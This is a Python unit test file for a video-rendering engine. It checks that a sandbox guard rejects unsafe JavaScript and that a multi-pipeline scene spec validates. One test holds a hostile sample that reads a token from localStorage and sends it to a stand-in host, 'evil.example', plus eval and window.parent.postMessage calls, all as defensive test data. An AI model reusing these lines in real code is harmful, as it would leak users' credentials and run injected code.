"""Phase C1 专项单元测试：创意代码沙盒安全拦截 + 跨 LookDev 管线 WorldSpec 端到端构造。"""

from __future__ import annotations

from pathlib import Path
import sys
import unittest

REPO_ROOT = Path(__file__).resolve().parents[2]
ENGINE_PARENT = REPO_ROOT / "source" / "payload" / "video-workflow"
if str(ENGINE_PARENT) not in sys.path:
    sys.path.insert(0, str(ENGINE_PARENT))

from engine.cinema.sandbox_guard import audit_sandbox_script  # noqa: E402
from engine.contracts.world_spec import (  # noqa: E402
    CameraCut,
    CanvasSpec,
    LookdevSpec,
    OverlayTrack,
    SimulationSpec,
    WorldEntity,
    WorldScene,
    WorldSpec,
    validate_world_spec,
)


class PhaseC1LookdevAndSandboxTests(unittest.TestCase):
    def test_sandbox_guard_blocks_unsafe_and_nondeterministic_scripts(self) -> None:
        safe_code = """
        import React from "react";
        export const CustomStage = ({ frame }: { frame: number }) => {
          const y = Math.sin(frame * 0.1) * 10;
          return <div style={{ transform: `translateY(${y}px)` }}>Safe</div>;
        };
        """
        res_ok = audit_sandbox_script(safe_code)
        self.assertTrue(res_ok.safe, f"合法确定性脚本不应被拦截: {res_ok.violations}")

        bad_code = """
        const secret = localStorage.getItem("token");
        fetch("https://evil.example/exfil?t=" + secret);
        const r = Math.random() + Date.now();
        eval("alert(1)");
        window.parent.postMessage("pwn", "*");
        """
        res_bad = audit_sandbox_script(bad_code, fallback_stage="ROIRevealStage2D")
        self.assertFalse(res_bad.safe)
        self.assertEqual(res_bad.fallback_stage, "ROIRevealStage2D")
        joined = "\n".join(res_bad.violations)
        self.assertIn("STORAGE_ACCESS", joined)
        self.assertIn("NETWORK_FETCH", joined)
        self.assertIn("NON_DETERMINISTIC", joined)
        self.assertIn("DYNAMIC_EXEC", joined)
        self.assertIn("HOST_ESCAPE", joined)

    def test_multi_lookdev_world_spec_pixel3d_plus_diagram2d_plus_blueprint(self) -> None:
        spec = WorldSpec(
            mode="world_multicam",
            canvas=CanvasSpec(width=1920, height=1080, fps=30),
            scenes=[
                WorldScene(
                    id="s_pixel",
                    lookdev=LookdevSpec(
                        pipeline="pixel_3d",
                        internal_resolution=[480, 270],
                        profile_rig="Pixel3DRigProfile",
                    ),
                    entities=[
                        WorldEntity(id="e1", actor_type="voxel_3d", props={"shape": "box", "color": "#38bdf8", "anim": "bob"}),
                        WorldEntity(id="e2", actor_type="voxel_3d", props={"shape": "cone", "color": "#f59e0b", "anim": "spin"}),
                    ],
                    simulation=SimulationSpec(stepped_actor_fps=12),
                ),
                WorldScene(
                    id="s_diagram",
                    lookdev=LookdevSpec(
                        pipeline="sharp_2d",
                        internal_resolution=[1920, 1080],
                        profile_rig="Sharp2DRigProfile",
                    ),
                    entities=[
                        WorldEntity(
                            id="e_diag",
                            actor_type="diagram_2d",
                            props={
                                "title": "ClipForge 渲染管线原理",
                                "nodes": [
                                    {"id": "n1", "title": "WorldSpec v2.1", "x": 360, "y": 420},
                                    {"id": "n2", "title": "StudioRigProfile", "x": 960, "y": 420},
                                ],
                                "edges": [{"from": "n1", "to": "n2", "label": "LookDev 分派"}],
                            },
                        )
                    ],
                ),
            ],
            cuts=[
                CameraCut(cut_id="S01", scene_id="s_pixel", t_start=0.0, t_end=1.5, trajectory="orbit"),
                CameraCut(cut_id="S02", scene_id="s_diagram", t_start=1.5, t_end=3.0, trajectory="pan_canvas"),
            ],
            overlay_tracks=[
                OverlayTrack(
                    track_type="subtitle",
                    t_start=0.0,
                    t_end=3.0,
                    style_id="glass_pill",
                    props={"text": "底层 480x270 像素 3D + 顶层 1080P 锐利字幕无缝切入无限 2D 逻辑画布"},
                )
            ],
        )
        ok, errs = validate_world_spec(spec)
        self.assertTrue(ok, f"跨管线 WorldSpec 必须合法: {errs}")


if __name__ == "__main__":
    unittest.main()
